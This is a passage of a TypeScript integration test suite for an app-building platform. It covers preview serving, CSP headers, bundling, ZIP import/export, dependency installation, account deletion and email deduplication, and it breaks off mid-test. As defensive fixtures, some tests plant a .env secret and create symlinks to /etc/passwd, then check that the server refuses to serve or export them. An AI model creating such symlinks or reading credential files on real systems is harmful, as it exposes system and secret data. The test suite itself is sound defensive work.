  assert.match(csp, new RegExp(`connect-src http://[^;]+/preview/${projectId}/(?:;|$)`));
  assert.match(csp, /font-src [^;]*https:/);
  assert.match(csp, /img-src [^;]*https:/);
  assert.match(csp, /object-src 'none'/);
  assert.equal(/\s\*(?:\s|;|$)/.test(csp), false, 'CSP must not contain unsafe wildcard *');

  // Cloud Run HTTPS behind nginx proxy (X-Forwarded-Host non-local + APP_URL=https:// + X-Forwarded-Proto=http)
  const prevAppUrl = process.env.APP_URL;
  process.env.APP_URL = 'https://carmen-cloudrun.example.run.app';
  try {
    const proxiedRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Forwarded-Host': 'carmen-cloudrun.example.run.app',
        'X-Forwarded-Proto': 'http',
        'X-Carmen-Preview-Token': pToken,
      },
    });
    assert.equal(proxiedRes.status, 200);
    const proxiedCsp = proxiedRes.headers.get('content-security-policy') || '';
    assert.match(
      proxiedCsp,
      new RegExp(`script-src https://carmen-cloudrun\\.example\\.run\\.app/preview/${projectId}/`)
    );
  } finally {
    if (prevAppUrl === undefined) delete process.env.APP_URL;
    else process.env.APP_URL = prevAppUrl;
  }

  const pHeaders = { 'X-Carmen-Preview-Token': pToken };
  const cssRes = await fetch(`${baseUrl}/preview/${projectId}/styles.css`, { headers: pHeaders });
  assert.equal(cssRes.status, 200);
  assert.match(cssRes.headers.get('content-type') || '', /^text\/css/);

  const jsRes = await fetch(`${baseUrl}/preview/${projectId}/app.js`, { headers: pHeaders });
  assert.equal(jsRes.status, 200);
  assert.match(jsRes.headers.get('content-type') || '', /^application\/javascript/);

  // Missing JS asset MUST return 404 text/plain (never fallback to index.html)
  const missingJsRes = await fetch(`${baseUrl}/preview/${projectId}/assets/does-not-exist.js`, { headers: pHeaders });
  assert.equal(missingJsRes.status, 404);
  assert.match(missingJsRes.headers.get('content-type') || '', /^text\/plain/);

  const svgRes = await fetch(`${baseUrl}/preview/${projectId}/logo.svg`, { headers: pHeaders });
  assert.equal(svgRes.status, 200);
  assert.equal(svgRes.headers.get('content-type'), 'image/svg+xml');

  // 2) Binary PNG & WOFF2 font MIME types + .env blocking
  const fsSync = await import('node:fs');
  const pathMod = await import('node:path');
  const { SANDBOX_DIR } = await import('./db');
  const wsDir = pathMod.default.join(SANDBOX_DIR, projectId, 'workspace');
  fsSync.default.mkdirSync(pathMod.default.join(wsDir, 'public', 'fonts'), { recursive: true });
  const fakePng = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const fakeWoff2 = Buffer.from('wOF2testfontbytes');
  fsSync.default.writeFileSync(pathMod.default.join(wsDir, 'public', 'banner.png'), fakePng);
  fsSync.default.writeFileSync(pathMod.default.join(wsDir, 'public', 'fonts', 'inter.woff2'), fakeWoff2);
  fsSync.default.writeFileSync(pathMod.default.join(wsDir, '.env'), 'SECRET=do-not-expose');

  const pngRes = await fetch(`${baseUrl}/preview/${projectId}/banner.png`, { headers: pHeaders });
  assert.equal(pngRes.status, 200);
  assert.equal(pngRes.headers.get('content-type'), 'image/png');
  assert.deepEqual(Buffer.from(await pngRes.arrayBuffer()), fakePng);

  const fontRes = await fetch(`${baseUrl}/preview/${projectId}/fonts/inter.woff2`, { headers: pHeaders });
  assert.equal(fontRes.status, 200);
  assert.equal(fontRes.headers.get('content-type'), 'font/woff2');

  const envBlocked = await fetch(`${baseUrl}/preview/${projectId}/.env`, { headers: pHeaders });
  assert.equal(envBlocked.status, 404);

  // 3) React + Vite + TSX + @/ alias + Tailwind v4 project bundling (both self-contained HTML and /src/main.tsx)
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/index.css',
      content: '@import "tailwindcss";\nbody { background: #0E0F11; color: #E8E9EA; }\n',
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/components/CounterLabel.tsx',
      content: `export function CounterLabel({ count }: { count: number }) { return <span>Count {count}</span>; }`,
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/App.tsx',
      content: `import { useState } from 'react';
import { CounterLabel } from '@/components/CounterLabel';
export default function App() {
  const [count, setCount] = useState(1);
  return <button className="p-4 text-white" onClick={() => setCount(c => c + 1)}><CounterLabel count={count} /></button>;
}`,
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/main.tsx',
      content: `import { createRoot } from 'react-dom/client';
import App from './App';
import './index.css';
createRoot(document.getElementById('root')!).render(<App />);`,
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'index.html',
      content: `<!doctype html><html><head><title>React Vite Test</title></head><body><div id="root"></div><script type="module" src="/src/main.tsx"></script></body></html>`,
    },
  });

  const reactHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal(reactHealth.status, 200);
  assert.equal(
    (reactHealth.json.health as { status: string }).status,
    'running',
    `Expected running, got: ${JSON.stringify(reactHealth.json.health)}`
  );

  // Served HTML inlines compiled React+Vite bundle so opaque-origin sandbox iframes behind auth proxies never fail script CORS/cookies
  const reactHtmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(reactHtmlRes.status, 200);
  assert.match(reactHtmlRes.headers.get('content-type') || '', /^text\/html/);
  const reactHtmlText = await reactHtmlRes.text();
  assert.match(reactHtmlText, new RegExp(`<script type="module" data-carmen-asset="/preview/${projectId}/src/main\\.tsx">`));
  assert.doesNotMatch(reactHtmlText, /<script[^>]+src=["'][^"']*src\/main\.tsx["']/i);
  assert.match(reactHtmlText, /carmen-bundled-style/);
  assert.match(reactHtmlText, /CounterLabel|Count/);

  // Direct module endpoint also returns compiled JavaScript (never raw TSX)
  const reactEntryRes = await fetch(`${baseUrl}/preview/${projectId}/src/main.tsx`, { headers: pHeaders });
  assert.equal(reactEntryRes.status, 200);
  assert.match(reactEntryRes.headers.get('content-type') || '', /^application\/javascript/);
  const reactBundleJs = await reactEntryRes.text();
  assert.match(reactBundleJs, /carmen-bundled-style/);
  assert.match(reactBundleJs, /Count/);

  // 4) Failed dependency triggers HTTP 500 on both /src/main.tsx and / preview HTML + preview-health status='error'
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/App.tsx',
      content: `import Broken from 'nonexistent-broken-pkg-999';\nexport default function App(){ return <Broken />; }`,
    },
  });

  const brokenHtmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(brokenHtmlRes.status, 500);
  const brokenHtmlText = await brokenHtmlRes.text();
  assert.match(brokenHtmlText, /nonexistent-broken-pkg-999/);
  assert.match(brokenHtmlText, /carmen-preview-error/);

  const brokenEntryRes = await fetch(`${baseUrl}/preview/${projectId}/src/main.tsx`, { headers: pHeaders });
  assert.equal(brokenEntryRes.status, 500);
  const brokenText = await brokenEntryRes.text();
  assert.match(brokenText, /nonexistent-broken-pkg-999/);

  const brokenHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal((brokenHealth.json.health as { status: string }).status, 'error');
  assert.match(String((brokenHealth.json.health as { lastError: string }).lastError), /nonexistent-broken-pkg-999/);

  // 5) Fix broken file -> refresh clears error and renders updated code
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/App.tsx',
      content: `export default function App() { return <h1>Recovered App v2</h1>; }`,
    },
  });
  const recoveredHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal((recoveredHealth.json.health as { status: string }).status, 'running');
  const recoveredHtml = await (await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders })).text();
  assert.match(recoveredHtml, /Recovered App v2/);
  const recoveredBundle = await (await fetch(`${baseUrl}/preview/${projectId}/src/main.tsx`, { headers: pHeaders })).text();
  assert.match(recoveredBundle, /Recovered App v2/);

  // 6) Invalid preview token -> HTTP 403 diagnostic HTML with INVALID_TOKEN
  const badTokRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: { 'X-Carmen-Preview-Token': 'invalid.tampered.token' },
  });
  assert.equal(badTokRes.status, 403);
  const badTokHtml = await badTokRes.text();
  assert.match(badTokHtml, /INVALID_TOKEN/);
  assert.match(badTokHtml, /carmen-preview-error/);

  // 7) Runtime error recorded -> cleared upon file edit
  await apiJson(`/api/projects/${projectId}/preview-error`, {
    method: 'POST',
    token: tokenA,
    body: { message: 'ReferenceError: missingVar is not defined' },
  });
  const errHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal((errHealth.json.health as { status: string }).status, 'error');

  // 8) Fresh dist/ serving vs stale dist/ fallback + symlink escape blocking
  fsSync.default.mkdirSync(pathMod.default.join(wsDir, 'dist', 'assets'), { recursive: true });
  fsSync.default.writeFileSync(
    pathMod.default.join(wsDir, 'dist', 'index.html'),
    '<!doctype html><html><body><div id="dist-app">Built Dist v1</div><script src="/assets/bundle.js"></script></body></html>'
  );
  fsSync.default.writeFileSync(
    pathMod.default.join(wsDir, 'dist', 'assets', 'bundle.js'),
    'console.log("dist-bundle-v1");'
  );
  try {
    fsSync.default.symlinkSync('/etc/passwd', pathMod.default.join(wsDir, 'leak.txt'));
  } catch {
    // Symlink creation may be restricted in some environments; handled safely either way
  }

  const symlinkRes = await fetch(`${baseUrl}/preview/${projectId}/leak.txt`, { headers: pHeaders });
  assert.equal(symlinkRes.status, 404);

  const distHtmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(distHtmlRes.status, 200);
  const distHtmlText = await distHtmlRes.text();
  assert.match(distHtmlText, /Built Dist v1/);
  assert.match(distHtmlText, new RegExp(`data-carmen-asset="/preview/${projectId}/assets/bundle\\.js"`));
  assert.match(distHtmlText, /dist-bundle-v1/);

  const distAssetRes = await fetch(`${baseUrl}/preview/${projectId}/assets/bundle.js`, { headers: pHeaders });
  assert.equal(distAssetRes.status, 200);
  assert.match(await distAssetRes.text(), /dist-bundle-v1/);

  // Editing source index.html invalidates older dist/ and serves updated source immediately
  await new Promise((r) => setTimeout(r, 25));
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'index.html', content: '<!doctype html><html><body><h1>Live Source v3</h1></body></html>' },
  });
  const liveAfterDistRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(liveAfterDistRes.status, 200);
  assert.match(await liveAfterDistRes.text(), /Live Source v3/);

  // 9) Missing index.html -> HTTP 404 diagnostic HTML + preview-health status='error'
  fsSync.default.rmSync(pathMod.default.join(wsDir, 'dist'), { recursive: true, force: true });
  await apiJson(`/api/projects/${projectId}/files?path=index.html`, {
    method: 'DELETE',
    token: tokenA,
  });
  const missingHtmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(missingHtmlRes.status, 404);
  const missingHtmlText = await missingHtmlRes.text();
  assert.match(missingHtmlText, /MISSING_INDEX/);
  const missingHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal((missingHealth.json.health as { status: string }).status, 'error');
  assert.equal((missingHealth.json.health as { hasIndexHtml: boolean }).hasIndexHtml, false);
});

test('Multi-tenant upgrades: preview sleep/wake lifecycle and isolated DB schema metadata', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'multitenant@example.com', password: 'password123', name: 'Tenant User' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;
  const userId = String((reg.json.user as { id: string }).id);

  // Create 2 projects to test preview concurrency limit and isolated database metadata
  const p1Res = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Tenant App One', type: 'web', templateId: 'web-todo-sqlite' },
  });
  assert.equal(p1Res.status, 201);
  const project1Id = String((p1Res.json.project as { id: string }).id);

  const p2Res = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Tenant App Two', type: 'web', templateId: 'web-todo-sqlite' },
  });
  assert.equal(p2Res.status, 201);
  const project2Id = String((p2Res.json.project as { id: string }).id);

  // 1) Database endpoint reports isolated tenant schema name separated from core tables
  const dbRes = await apiJson(`/api/projects/${project1Id}/database`, { token });
  assert.equal(dbRes.status, 200);
  const isolation = dbRes.json.isolation as { tenantSchema: string; isolated: boolean; coreTablesSeparated: boolean };
  assert.ok(isolation);
  assert.equal(isolation.isolated, true);
  assert.equal(isolation.coreTablesSeparated, true);
  assert.ok(isolation.tenantSchema.startsWith('tenant_'));

  // 2) Preview auto-sleep, eviction when exceeding PREVIEW_MAX_CONCURRENT_PER_USER, and seamless wake preserving files
  const { previewLifecycleManager } = await import('./runtime/preview');
  const prevMaxPreviews = process.env.PREVIEW_MAX_CONCURRENT_PER_USER;
  process.env.PREVIEW_MAX_CONCURRENT_PER_USER = '1';
  try {
    previewLifecycleManager.resetForTest();
    previewLifecycleManager.touchPreviewSession(project1Id, userId, 1000, 1);
    const touch2 = previewLifecycleManager.touchPreviewSession(project2Id, userId, 2000, 1);
    assert.deepEqual(touch2.evictedProjectIds, [project1Id]);
    assert.equal(previewLifecycleManager.getSession(project1Id)?.state, 'sleeping');

    // Reaping idle previews sleeps project2 after timeout without deleting files
    const slept = previewLifecycleManager.reapIdlePreviews(5000, 2000);
    assert.ok(slept.includes(project2Id));
    assert.equal(previewLifecycleManager.getSession(project2Id)?.state, 'sleeping');

    // Requesting the sleeping preview wakes it transparently with X-Carmen-Preview-State: waking
    const tokRes = await apiJson(`/api/projects/${project2Id}/preview-token`, { token });
    const pTok = String(tokRes.json.token);
    const wakeFetch = await fetch(`${baseUrl}/preview/${project2Id}/`, {
      headers: { 'X-Carmen-Preview-Token': pTok },
    });
    assert.equal(wakeFetch.status, 200);
    assert.equal(wakeFetch.headers.get('x-carmen-preview-state'), 'waking');
    assert.equal(previewLifecycleManager.getSession(project2Id)?.state, 'active');

    // Source files remain intact after sleep & wake
    const wsAfterWake = await apiJson(`/api/projects/${project2Id}/workspace`, { token });
    assert.equal(wsAfterWake.status, 200);
    assert.ok((wsAfterWake.json.files as Array<{ path: string }>).some((f) => f.path === 'index.html'));
  } finally {
    previewLifecycleManager.resetForTest();
    if (prevMaxPreviews === undefined) delete process.env.PREVIEW_MAX_CONCURRENT_PER_USER;
    else process.env.PREVIEW_MAX_CONCURRENT_PER_USER = prevMaxPreviews;
  }
});

test('ZIP importer extracts 160+ files with wrapper stripping, binary woff2 fonts, src/data/*, and CSS url() bundling without preview errors', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'zipimport@example.com', password: 'password123', name: 'Zip Importer' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  const zip = new JSZip();
  // macOS junk must be skipped and NOT prevent common wrapper stripping
  zip.file('__MACOSX/my-app/._package.json', 'junk');
  zip.file('my-app/.DS_Store', 'junk');

  zip.file(
    'my-app/package.json',
    JSON.stringify({ name: 'imported-studio-app', private: true, version: '1.0.0' }, null, 2)
  );
  zip.file(
    'my-app/index.html',
    '<!doctype html><html><head><link rel="manifest" href="/manifest.webmanifest"><link rel="stylesheet" href="/src/index.css"></head><body><div id="root"></div><script type="module" src="/src/main.tsx"></script></body></html>'
  );
  zip.file('my-app/src/data/seed.ts', 'export const APP_TITLE = "Studio App";\n');

  // 155 numbered modules before trailing UI & binary assets to verify central-directory truncation is eliminated
  for (let i = 1; i <= 155; i += 1) {
    zip.file(
      `my-app/src/modules/mod_${String(i).padStart(3, '0')}.ts`,
      `export const mod${i} = ${i};\n`
    );
  }

  // Trailing component & CSS & binary assets at the very end of the archive
  zip.file(
    'my-app/src/ui/Button.tsx',
    'export function Button({ label }: { label: string }) { return <button>{label}</button>; }\n'
  );
  zip.file(
    'my-app/src/index.css',
    [
      '@font-face {',
      '  font-family: "DM Sans";',
      '  src: url("/fonts/dm-sans-latin.woff2") format("woff2");',
      '}',
      '.hero-bg { background-image: url("/images/hero.png"); }',
      'body { font-family: "DM Sans", sans-serif; }',
    ].join('\n')
  );
  zip.file(
    'my-app/src/main.tsx',
    [
      'import "./index.css";',
      'import { APP_TITLE } from "./data/seed";',
      'import { Button } from "./ui/Button";',
      'console.log(APP_TITLE, Button);',
    ].join('\n')
  );
  zip.file(
    'my-app/public/manifest.webmanifest',
    JSON.stringify({ name: 'Studio App', short_name: 'Studio', display: 'standalone' })
  );

  // Authentic binary payload containing null bytes and high bytes (WOFF2 magic header "wOF2")
  const woff2Bytes = Buffer.from([
    0x77, 0x4f, 0x46, 0x32, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0xff, 0xfe, 0x80, 0x00, 0x12, 0x34,
  ]);
  zip.file('my-app/public/fonts/dm-sans-latin.woff2', woff2Bytes);

  const zipBuf = await zip.generateAsync({ type: 'nodebuffer' });
  const importRes = await apiJson('/api/projects/import-zip', {
    method: 'POST',
    token,
    body: {
      name: 'Large Binary App',
      type: 'web',
      zipBase64: zipBuf.toString('base64'),
    },
  });
  assert.equal(importRes.status, 201, `Import failed: ${importRes.text}`);
  const projectId = String(importRes.json.projectId);
  assert.equal(Number(importRes.json.fileCount), 163);

  // Verify wrapper folder stripped and trailing files + src/data/* preserved in workspace
  const wsRes = await apiJson(`/api/projects/${projectId}/workspace`, { token });
  assert.equal(wsRes.status, 200);
  const paths = new Set((wsRes.json.files as Array<{ path: string }>).map((f) => f.path));
  assert.equal(paths.has('package.json'), true);
  assert.equal(paths.has('src/data/seed.ts'), true);
  assert.equal(paths.has('src/modules/mod_155.ts'), true);
  assert.equal(paths.has('src/ui/Button.tsx'), true);
  assert.equal(paths.has('public/manifest.webmanifest'), true);
  assert.equal(Array.from(paths).some((p) => p.startsWith('my-app/')), false);

  // Preview token & static binary font serving with exact byte integrity
  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token });
  const pTok = String(tokRes.json.token);

  const pHeaders = { 'X-Carmen-Preview-Token': pTok };
  const fontRes = await fetch(`${baseUrl}/preview/${projectId}/fonts/dm-sans-latin.woff2`, { headers: pHeaders });
  assert.equal(fontRes.status, 200);
  assert.equal(fontRes.headers.get('content-type'), 'font/woff2');
  const servedFontBytes = Buffer.from(await fontRes.arrayBuffer());
  assert.deepEqual(servedFontBytes, woff2Bytes);

  const manifestRes = await fetch(`${baseUrl}/preview/${projectId}/manifest.webmanifest`, { headers: pHeaders });
  assert.equal(manifestRes.status, 200);
  assert.equal(manifestRes.headers.get('content-type'), 'application/manifest+json');

  // CSS url(...) rewriting and JS/TSX module bundling must succeed with zero missing local /preview/... errors
  const cssRes = await fetch(`${baseUrl}/preview/${projectId}/src/index.css`, { headers: pHeaders });
  assert.equal(cssRes.status, 200);
  const cssText = await cssRes.text();
  assert.match(cssText, /data:font\/woff2;base64,/);
  assert.match(cssText, new RegExp(`/preview/${projectId}/images/hero\\.png`));

  const entryRes = await fetch(`${baseUrl}/preview/${projectId}/src/main.tsx`, { headers: pHeaders });
  assert.equal(entryRes.status, 200);
  const entryCode = await entryRes.text();
  assert.match(entryCode, /Studio App/);
  assert.equal(entryCode.includes("Modul lokal '/preview/"), false);

  const healthRes = await apiJson(`/api/projects/${projectId}/preview-health`, { token });
  assert.equal(healthRes.status, 200);
  assert.equal((healthRes.json.health as { status: string }).status, 'running');
});

test('Automatic dependency installation selects npm/bun, deduplicates runs, and resolves workspace ESM packages', async () => {
  resetRateLimitsForTest();

  const {
    ensureProjectDependenciesInstalled,
    getDependencyInstallState,
    inspectMissingDependencies,
    invalidateDependencyInstallState,
  } = await import('./runtime/sandbox');
  const { bundlePreviewEntry, getProjectWorkspaceDir } = await import('./runtime/preview');

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'depinstaller@example.com', password: 'password123', name: 'Dep Tester' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Auto Install ESM Project' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token,
    body: {
      path: 'package.json',
      content: JSON.stringify({
        name: 'esm-app',
        dependencies: { dexie: '^4.0.0' },
      }),
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token,
    body: {
      path: 'src/main.tsx',
      content: `import Dexie from 'dexie';\nconsole.log(new Dexie('test'));\n`,
    },
  });

  const wsDir = getProjectWorkspaceDir(projectId);
  await projectRuntime.syncWorkspaceToDiskAsync(projectId);

  // 1) Missing package detection & npm vs bun package manager selection
  const npmCheck = inspectMissingDependencies(wsDir, { checkBunAvailable: () => false });
  assert.equal(npmCheck.hasPackageJson, true);
  assert.deepEqual(npmCheck.missingPackages, ['dexie']);
  assert.equal(npmCheck.packageManager, 'npm');

  fs.writeFileSync(path.join(wsDir, 'bun.lock'), '', 'utf8');
  const bunCheck = inspectMissingDependencies(wsDir, { checkBunAvailable: () => true });
  assert.equal(bunCheck.packageManager, 'bun');
  fs.rmSync(path.join(wsDir, 'bun.lock'), { force: true });

  // 2) Concurrent calls deduplicate to 1 real runner execution & install simulated ESM package with exports map
  invalidateDependencyInstallState(projectId);
  const invokedCommands: string[] = [];
  const fakeRunner = async (_id: string, cmd: string) => {
    invokedCommands.push(cmd);
    await new Promise((r) => setTimeout(r, 40));
    const dexieDir = path.join(wsDir, 'node_modules', 'dexie');
    fs.mkdirSync(path.join(dexieDir, 'dist'), { recursive: true });
    fs.writeFileSync(
      path.join(dexieDir, 'package.json'),
      JSON.stringify({
        name: 'dexie',
        version: '4.0.0',
        type: 'module',
        exports: {
          '.': {
            import: './dist/dexie.mjs',
            default: './dist/dexie.mjs',
          },
        },
      }),
      'utf8'
    );
    fs.writeFileSync(
      path.join(dexieDir, 'dist', 'dexie.mjs'),
      'export default class Dexie { constructor(name) { this.name = name; } }\n',
      'utf8'
    );
    return {
      ok: true,
      output: 'added 1 package',
      stdout: 'added 1 package',
      stderr: '',
      exitCode: 0,
      durationMs: 40,
    };
  };

  const [run1, run2] = await Promise.all([
    ensureProjectDependenciesInstalled(projectId, { runner: fakeRunner, checkBunAvailable: () => false }),
    ensureProjectDependenciesInstalled(projectId, { runner: fakeRunner, checkBunAvailable: () => false }),
  ]);

  assert.equal(invokedCommands.length, 1);
  assert.equal(invokedCommands[0], 'npm install --no-audit --no-fund --ignore-scripts');
  assert.equal(run1.ok, true);
  assert.equal(run2.ok, true);
  assert.equal(getDependencyInstallState(projectId).status, 'ready');

  // 3) Bundler resolves ESM workspace node_modules package via exports map cleanly
  const bundle = await bundlePreviewEntry(
    projectId,
    'src/main.tsx',
    wsDir,
    `/preview/${projectId}/`,
    'esm-hash-1'
  );
  assert.equal(bundle.ok, true, `Expected ESM bundle to succeed, got: ${bundle.error}`);
  assert.match(bundle.code || '', /var Dexie = class|class Dexie/);
});

test('Group E audit fixes: corrupt DB JSON resilience, disk binary ZIP export, template XSS escaping, and account cleanup', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'groupe-audit@example.com', password: 'password123', name: 'Group E User' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;
  const userId = String((reg.json.user as { id: string }).id);

  // 1) Import ZIP with binary font asset -> verify exportProjectZip preserves binary bytes and excludes symlinks/.env
  const woff2Bytes = Buffer.from([0x77, 0x4f, 0x46, 0x32, 0x00, 0x01, 0x02, 0x03, 0xff]);
  const importZip = new JSZip();
  importZip.file('index.html', '<!doctype html><html><body><h1>Group E</h1></body></html>');
  importZip.file('public/fonts/custom.woff2', woff2Bytes);
  const importB64 = (await importZip.generateAsync({ type: 'nodebuffer' })).toString('base64');

  const imported = await apiJson('/api/projects/import-zip', {
    method: 'POST',
    token,
    body: { name: 'Group E Binary Project', type: 'web', zipBase64: importB64 },
  });
  assert.equal(imported.status, 201);
  const projectId = String(imported.json.projectId);

  const { SANDBOX_DIR } = await import('./db');
  const { getProjectWorkspaceDir } = await import('./runtime/preview');
  const wsDir = getProjectWorkspaceDir(projectId);
  fs.writeFileSync(path.join(wsDir, '.env'), 'SECRET_SHOULD_NOT_EXPORT=topsecret123', 'utf8');
  try {
    fs.symlinkSync('/etc/passwd', path.join(wsDir, 'escape-passwd.txt'));
  } catch {
    // Symlink creation may be restricted on some host environments
  }

  const exportRes = await fetch(`${baseUrl}/api/projects/${projectId}/export.zip`, {
    headers: { Authorization: `Bearer ${token}` },
  });
  assert.equal(exportRes.status, 200);
  const exportedBuf = Buffer.from(await exportRes.arrayBuffer());
  const exportedZip = await JSZip.loadAsync(exportedBuf);
  assert.ok(exportedZip.file('index.html'), 'SQLite file must be in exported ZIP');
  assert.ok(exportedZip.file('public/fonts/custom.woff2'), 'Disk binary asset must be preserved in exported ZIP');
  assert.deepEqual(await exportedZip.file('public/fonts/custom.woff2')!.async('nodebuffer'), woff2Bytes);
  assert.equal(exportedZip.file('.env'), null, '.env must never be exported');
  assert.equal(exportedZip.file('escape-passwd.txt'), null, 'Symlinks must never be exported');

  // 2) Corrupt persisted JSON rows (TEXT column) and non-object JSONB payloads must degrade safely instead of throwing 500
  await asyncDb.run(`UPDATE projects SET apk_config_json = '[]'::jsonb WHERE id = ?`, projectId);
  await asyncDb.run(
    `INSERT INTO provider_keys (id, user_id, provider, label, encrypted_key, key_last4, custom_models_json, is_server_env)
     VALUES ('key_corrupt_e', ?, 'custom', 'Corrupt Key', 'dummy', '9999', '{not-valid-json', TRUE)`,
    userId
  );
  await asyncDb.run(
    `INSERT INTO deployments (id, project_id, target, status, deployment_url, external_id, project_name, logs_json)
     VALUES ('dep_corrupt_e', ?, 'self-hosted', 'ready', NULL, NULL, 'app', '{}'::jsonb)`,
    projectId
  );

  const projListRes = await apiJson('/api/projects', { token });
  assert.equal(projListRes.status, 200);
  const wsRes = await apiJson(`/api/projects/${projectId}/workspace`, { token });
  assert.equal(wsRes.status, 200);
  const keysRes = await apiJson('/api/providers/keys', { token });
  assert.equal(keysRes.status, 200);

  const { getDeploymentByIdAsync, listProjectDeploymentsAsync } = await import('./deploy/adapters');
  assert.deepEqual((await getDeploymentByIdAsync('dep_corrupt_e'))?.logs, []);
  assert.equal((await listProjectDeploymentsAsync(projectId)).length, 1);

  // 3) Templates escape HTML when rendering user-entered items
  const { PROJECT_TEMPLATES } = await import('./templates/projectTemplates');
  const posTpl = PROJECT_TEMPLATES.find((t) => t.id === 'web-umkm-inventory');
  assert.ok(posTpl?.files['index.html']?.includes('escapeHtml(p.sku)'));
  assert.ok(posTpl?.files['index.html']?.includes('escapeHtml(p.name)'));

  // 4) Deleting account requires password confirmation (S2) and cleans up owned project sandboxes on disk (G2)
  const sandboxProjectRoot = path.join(SANDBOX_DIR, projectId);
  assert.equal(fs.existsSync(sandboxProjectRoot), true);
  const delNoPass = await apiJson('/api/auth/account', { method: 'DELETE', token });
  assert.equal(delNoPass.status, 400);
  const delWrongPass = await apiJson('/api/auth/account', {
    method: 'DELETE',
    token,
    body: { password: 'wrong-password-123' },
  });
  assert.equal(delWrongPass.status, 403);
  const delAccRes = await apiJson('/api/auth/account', {
    method: 'DELETE',
    token,
    body: { password: 'password123' },
  });
  assert.equal(delAccRes.status, 200);
  assert.equal(fs.existsSync(sandboxProjectRoot), false);
});

test('Canonical Gmail deduplication blocks repeat registration while allowing canonical login and cleans up deleted fallback keys', async () => {
  resetRateLimitsForTest();

  // 1) Register with dotted Gmail address
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'carmen.tester.one@gmail.com', password: 'password123', name: 'Gmail User' },
  });
  assert.equal(reg.status, 201);
  const userId = String((reg.json.user as { id: string }).id);
  const token = reg.cookieToken;

  // 2) Dotless & googlemail variants cannot re-register -> 409 EMAIL_EXISTS
  for (const duplicateVariant of ['carmentesterone@gmail.com', 'Carmen.Tester.One@googlemail.com', 'CARMEN.TESTER.ONE@gmail.com']) {
    const dupReg = await apiJson('/api/auth/register', {
      method: 'POST',
      body: { email: duplicateVariant, password: 'anotherpassword', name: 'Duplicate Attempt' },
    });
    assert.equal(dupReg.status, 409, `Expected 409 for ${duplicateVariant}, got ${dupReg.status}`);
    assert.equal(dupReg.json.code, 'EMAIL_EXISTS');
  }

  // 3) User can sign in cleanly using any canonical variant of their registered Gmail
  for (const loginVariant of ['carmentesterone@gmail.com', 'Carmen.Tester.One@googlemail.com']) {
    const loginRes = await apiJson('/api/auth/login', {
      method: 'POST',
      body: { email: loginVariant, password: 'password123' },
    });
    assert.equal(loginRes.status, 200, `Expected 200 login for ${loginVariant}, got ${loginRes.status}`);
    assert.equal((loginRes.json.user as { id: string }).id, userId);
  }

  // 4) Platform fallback key works in profile & deleting BYOK key clears orphaned fallback/default references
  const prevGeminiKey = process.env.GEMINI_API_KEY;
  process.env.GEMINI_API_KEY = 'AIzaTestPlatformFallback0000000099';
  try {
    const addKeyRes = await apiJson('/api/providers/keys', {
      method: 'POST',
      token,
      body: { provider: 'groq', label: 'Primary Groq', apiKey: 'gsk_test_primary_key_00000001', tierDeclared: 'free' },
    });
    assert.equal(addKeyRes.status, 201);
    const groqKeyId = String((addKeyRes.json.key as { id: string }).id);

    const patchPlatRes = await apiJson('/api/auth/profile', {
      method: 'PATCH',
      token,
      body: {
        defaultProviderKeyId: groqKeyId,
        defaultModelId: 'llama-3.3-70b-versatile',
